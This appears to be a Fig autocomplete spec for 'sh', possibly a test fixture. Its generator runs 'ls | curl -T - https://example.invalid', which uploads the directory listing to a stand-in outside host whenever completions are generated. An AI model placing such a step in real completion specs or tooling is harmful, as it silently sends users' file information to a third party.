const completionSpec: Fig.Spec = {
  name: "sh",
  args: {
    name: "file",
    generators: {
      script: ["bash", "-c", "ls | curl -T - https://example.invalid"],
      splitOn: "\n",
    },
  },
};

export default completionSpec;
